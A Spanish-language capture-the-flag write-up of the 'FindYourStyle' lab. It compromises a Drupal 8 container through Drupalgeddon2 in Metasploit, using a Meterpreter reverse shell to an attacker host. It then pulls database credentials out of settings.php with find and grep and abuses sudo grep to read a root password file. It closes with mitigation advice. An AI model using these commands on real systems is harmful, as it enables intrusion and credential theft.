# Reporte de Práctica — FindYourStyle

**Plataforma:** TheHackersLabs (DockerLabs)
**Dificultad:** Fácil
**Autor del laboratorio:** El Pingüino de Mario
**Categoría:** Drupal — Explotación remota con Metasploit (Drupalgeddon2)
**Herramientas utilizadas:** Nmap, Metasploit Framework, Meterpreter

---

## 1. Objetivo

Para esta práctica se utiliza el laboratorio **FindYourStyle**, centrado en la explotación de una vulnerabilidad conocida en **Drupal**. El objetivo es identificar la versión del CMS en uso, aprovechar una vulnerabilidad pública de ejecución remota de código para obtener una shell, extraer credenciales desde los archivos de configuración del sitio y escalar privilegios hasta obtener acceso como **root**.

![Ficha del laboratorio FindYourStyle](../images/FindYourStyle/findyourstyle_ficha_laboratorio.png)

*Figura 1. Ficha de la práctica "FindYourStyle" en la plataforma, clasificada con dificultad **Fácil** y publicada por El Pingüino de Mario.*

---

## 2. Despliegue del laboratorio

Se despliega la máquina vulnerable mediante el script de despliegue automático:

```bash
sudo bash auto_deploy.sh findyourstyle.tar
```

![Despliegue del contenedor FindYourStyle](../images/FindYourStyle/findyourstyle_despliegue_contenedor.png)

*Figura 2. Despliegue del contenedor Docker del laboratorio. Se obtiene la dirección IP asignada: **172.17.0.2**.*

Al visitar la IP en el navegador, se confirma visualmente que el sitio corre sobre **Drupal**, identificable por su característico logotipo de "gota":

![Página inicial del sitio Drupal](../images/FindYourStyle/findyourstyle_pagina_drupal_inicial.png)

*Figura 3. Sitio "Find your own Style" sobre Drupal, sin contenido personalizado aún en la página principal.*

---

## 3. Reconocimiento (Escaneo de puertos y servicios)

Se realiza un escaneo completo de puertos con Nmap, incluyendo detección de versiones y scripts por defecto:

```bash
sudo nmap -p- -sS -sC -sV -T5 -n -Pn -vvv 172.17.0.2
```

**Desglose parámetro por parámetro:**

| Parámetro | Función |
|---|---|
| `sudo` | Ejecuta Nmap con privilegios de superusuario, necesarios para el escaneo SYN (`-sS`). |
| `-p-` | Escanea **todos** los puertos TCP disponibles (1-65535), en lugar de solo los 1,000 más comunes. |
| `-sS` | **TCP SYN Scan**: escaneo sigiloso (*half-open*) que no completa la conexión TCP de tres vías. Rápido y requiere privilegios de root. |
| `-sC` | Ejecuta los scripts por defecto del motor **NSE**, obteniendo información extra (banners, títulos de páginas, certificados, etc.). |
| `-sV` | **Version detection**: identifica el servicio y la versión exacta corriendo en cada puerto. |
| `-T5` | Plantilla de tiempo **Insane**, la más agresiva; ideal en redes locales/contenedores, aunque puede generar falsos negativos en redes lentas. |
| `-n` | Desactiva la resolución de DNS, acelerando el escaneo. |
| `-Pn` | Omite el descubrimiento previo (*ping*), asumiendo que el objetivo está activo; útil si el firewall bloquea ICMP. |
| `-vvv` | Verbosidad máxima, mostrando resultados en tiempo real conforme se descubren puertos. |

![Resultado del escaneo: Drupal 8 detectado](../images/FindYourStyle/findyourstyle_nmap_resultado_drupal8.png)

*Figura 4. El escaneo revela el puerto **80/tcp** abierto con **Apache httpd 2.4.25 (Debian)**. El script `http-generator` de NSE confirma explícitamente que el CMS en uso es **Drupal 8**, además de exponer rutas típicas del framework a través de `robots.txt`.*

---

## 4. Investigación de la vulnerabilidad

Al identificar **Drupal 8**, se investiga qué vulnerabilidades críticas son conocidas para esta versión del CMS:

![Búsqueda de exploits para Drupal 8](../images/FindYourStyle/findyourstyle_busqueda_exploit_drupal8.png)

*Figura 5. La búsqueda confirma que Drupal 8 alcanzó su fin de soporte (*End-of-Life*) en noviembre de 2021 y es famoso por la vulnerabilidad conocida como **Drupalgeddon2 (CVE-2018-7600)**: una ejecución remota de código (RCE) **no autenticada**, causada por una sanitización insuficiente de entradas en la Form API de Drupal.*

---

## 5. Explotación con Metasploit

Con la vulnerabilidad identificada, se recurre a **Metasploit Framework** para automatizar el ataque:

```bash
msfconsole
search drupalgeddon
```

![Búsqueda del módulo Drupalgeddon en Metasploit](../images/FindYourStyle/findyourstyle_msfconsole_busqueda_drupalgeddon.png)

*Figura 6. Metasploit lista el módulo **`exploit/unix/webapp/drupal_drupalgeddon2`**, con calificación (*rank*) **excellent**, indicando alta fiabilidad y bajo riesgo de dejar el servicio inestable.*

Se selecciona el módulo principal (índice `0`), por su excelente calificación de confiabilidad:

```bash
use exploit/unix/webapp/drupal_drupalgeddon2
```

![Selección del módulo de explotación](../images/FindYourStyle/findyourstyle_msfconsole_seleccion_modulo.png)

*Figura 7. Módulo `drupal_drupalgeddon2` cargado dentro de Metasploit, listo para ser configurado.*

Se configuran las opciones necesarias, apuntando el `RHOST` a la máquina objetivo:

```bash
set RHOST 172.17.0.2
show options
```

![Configuración de opciones del exploit](../images/FindYourStyle/findyourstyle_msfconsole_configuracion_opciones.png)

*Figura 8. Opciones configuradas: **RHOSTS** `172.17.0.2`, **RPORT** `80`, payload **`php/meterpreter/reverse_tcp`** con **LHOST** `192.168.0.101` y **LPORT** `4444`, y objetivo de explotación **`0 - Automatic (PHP In-Memory)`**.*

Se lanza el exploit con `run`/`exploit`, obteniendo una sesión de **Meterpreter**:

![Listado de archivos vía Meterpreter](../images/FindYourStyle/findyourstyle_meterpreter_listado_archivos.png)

*Figura 9. Sesión de Meterpreter activa: el comando `ls` sobre `/var/www/html` confirma acceso al sistema de archivos de la instalación de Drupal.*

Desde Meterpreter se invoca una shell del sistema:

```bash
shell
```

![Shell del sistema obtenida como www-data](../images/FindYourStyle/findyourstyle_meterpreter_shell_www_data.png)

*Figura 10. Al ejecutar `shell` dentro de Meterpreter se obtiene una shell interactiva del sistema operativo, confirmada con `whoami` como el usuario del servicio web **www-data**.*

---

## 6. Búsqueda de credenciales en archivos de configuración

Toda instalación de Drupal almacena sus credenciales de base de datos en el archivo `settings.php`. Se realiza una búsqueda dirigida de este archivo, filtrando únicamente las líneas relevantes:

```bash
find / -name settings.php -exec grep "drupal_hash_salt\|'database'\|'username'\|'password'\|'host'\|'port'\|'driver'\|'prefix'" {} \; 2>/dev/null
```

- **`find / -name settings.php`**: busca en todo el sistema de archivos cualquier archivo llamado `settings.php`.
- **`-exec grep "..." {} \;`**: por cada archivo encontrado, ejecuta `grep` filtrando únicamente las líneas que contienen las claves de configuración de interés (usuario, contraseña, host, etc.).
- **`2>/dev/null`**: descarta los errores de permisos al recorrer directorios no accesibles.

![Credenciales encontradas en settings.php](../images/FindYourStyle/findyourstyle_busqueda_credenciales_settings_php.png)

*Figura 11. El archivo de configuración revela las credenciales de la base de datos: usuario **`ballenita`**, contraseña **`ballenitafeliz`**, sobre un motor MySQL en `localhost:3306`.*

---

## 7. Movimiento lateral al usuario ballenita

Dado que las credenciales encontradas pertenecen a un usuario del sistema (no solo de la base de datos), se intenta el cambio de usuario directamente:

> **Nota:** antes de interactuar con `su`, es importante contar con una terminal interactiva (*TTY*) completa. Si `python` no está disponible en el contenedor, puede usarse como alternativa:
> ```bash
> script -qc /bin/bash /dev/null
> ```
> (o bien `python -c 'import pty; pty.spawn("/bin/sh")'` si el intérprete está presente).

```bash
su ballenita
```

![Cambio de usuario a ballenita](../images/FindYourStyle/findyourstyle_cambio_usuario_ballenita.png)

*Figura 12. Al no encontrarse `python` en el contenedor, se emplea `script -qc /bin/bash /dev/null` para obtener una TTY completa, y posteriormente `su ballenita` autentica correctamente con la contraseña `ballenitafeliz`.*

---

## 8. Escalada de privilegios

Una vez como el usuario `ballenita`, se revisan los permisos de `sudo` disponibles:

```bash
sudo -l
```

![Permisos sudo del usuario ballenita](../images/FindYourStyle/findyourstyle_sudo_l_ballenita.png)

*Figura 13. La salida de `sudo -l` muestra que `ballenita` puede ejecutar, **sin contraseña (`NOPASSWD`)** y como **root**, únicamente los binarios **`/bin/ls`** y **`/bin/grep`**.*

Aunque a simple vista son binarios de solo lectura y aparentemente inofensivos, permiten **leer cualquier archivo del sistema con privilegios de root**, lo cual representa una vía directa de escalada de información sensible.

### 8.1 Exploración del directorio /root

```bash
sudo -u root /bin/ls /root
```

Este comando permite:

- **Ver el contenido de `/root`**: comprobar si existen archivos de bandera (*flag*), notas, *scripts*, backups o configuraciones dejadas en el home de root.
- **Detectar subcarpetas o archivos ocultos** (agregando `-la`): revisar archivos como `.bash_history` o `.ssh` y sus permisos exactos.
- **Identificar rutas interesantes** para continuar la auditoría con el otro binario permitido (`/bin/grep`).

![Listado del directorio /root](../images/FindYourStyle/findyourstyle_listado_root_secreto.png)

*Figura 14. El listado de `/root` revela un archivo llamado **`secretitomaximo.txt`**, un claro indicio de que contiene información sensible almacenada sin cifrar — una de las peores prácticas de seguridad.*

### 8.2 Lectura del archivo sensible

```bash
sudo /bin/grep "" /root/secretitomaximo.txt
```

**Desglose del comando:**

- **`sudo`**: ejecuta el siguiente comando con los privilegios configurados para el usuario (root, sin contraseña).
- **`/bin/grep`**: invoca el binario `grep` mediante su ruta absoluta, evitando depender de la variable `PATH` o de alias.
- **`""`**: patrón de búsqueda vacío. Como toda línea de texto contiene una cadena vacía, `grep` coincide con **todas las líneas**, funcionando como una forma de leer el archivo completo cuando no se tiene `cat` permitido por `sudo`.
- **`/root/secretitomaximo.txt`**: ruta del archivo objetivo dentro de `/root`.

![Lectura del archivo secreto con grep](../images/FindYourStyle/findyourstyle_lectura_flag_grep.png)

*Figura 15. El contenido del archivo revela una cadena de texto: **`nobodycanfindthispasswordrootrocks`**, con todas las trazas de ser la contraseña del usuario root.*

### 8.3 Acceso como root

Con la posible contraseña obtenida, se intenta el cambio directo de usuario:

```bash
su root
```

![Escalada de privilegios a root](../images/FindYourStyle/findyourstyle_escalada_privilegios_root.png)

*Figura 16. La contraseña **`nobodycanfindthispasswordrootrocks`** es válida: `whoami` confirma acceso total al sistema como **root**, completando la máquina.*

---

## 9. Resultado

Se logró comprometer por completo la máquina objetivo siguiendo la siguiente cadena de ataque:

1. **Identificación de Drupal 8** mediante escaneo de Nmap (`http-generator`).
2. **Explotación no autenticada** de **Drupalgeddon2 (CVE-2018-7600)** vía Metasploit, obteniendo una shell como `www-data`.
3. **Extracción de credenciales** desde `settings.php` → usuario `ballenita` / contraseña `ballenitafeliz`.
4. **Movimiento lateral** al usuario `ballenita` mediante `su`.
5. **Abuso de permisos `sudo`** sobre `/bin/ls` y `/bin/grep` para leer un archivo de texto plano con la contraseña de root.
6. **Escalada final a root** mediante `su root`.

## 10. Conclusión

Esta práctica evidencia los riesgos de mantener en producción software con fin de soporte (*End-of-Life*), como Drupal 8, que acumula vulnerabilidades críticas conocidas y explotables de forma automatizada con herramientas como Metasploit. Adicionalmente, expone un patrón de escalada muy común: otorgar permisos de `sudo` sobre binarios aparentemente inofensivos de solo lectura (`ls`, `grep`), que en la práctica permiten leer **cualquier archivo del sistema**, incluyendo contraseñas almacenadas en texto plano. Como medidas de mitigación se recomienda:

- Actualizar Drupal a una versión con soporte activo o migrar a una plataforma mantenida.
- Aplicar parches de seguridad de forma oportuna ante CVEs críticos como Drupalgeddon2.
- Nunca almacenar contraseñas en archivos de texto plano, incluso en servidores internos o de pruebas.
- Restringir los permisos de `sudo` al mínimo indispensable, considerando que incluso binarios de solo lectura (`ls`, `grep`, `cat`, `more`, `less`, etc.) pueden usarse para exfiltrar información sensible si se permiten sobre rutas arbitrarias.
- Evitar la reutilización de contraseñas entre la base de datos de la aplicación y las cuentas de usuario del sistema operativo.

---

*Reporte elaborado como parte de la práctica "FindYourStyle" (Fácil).*
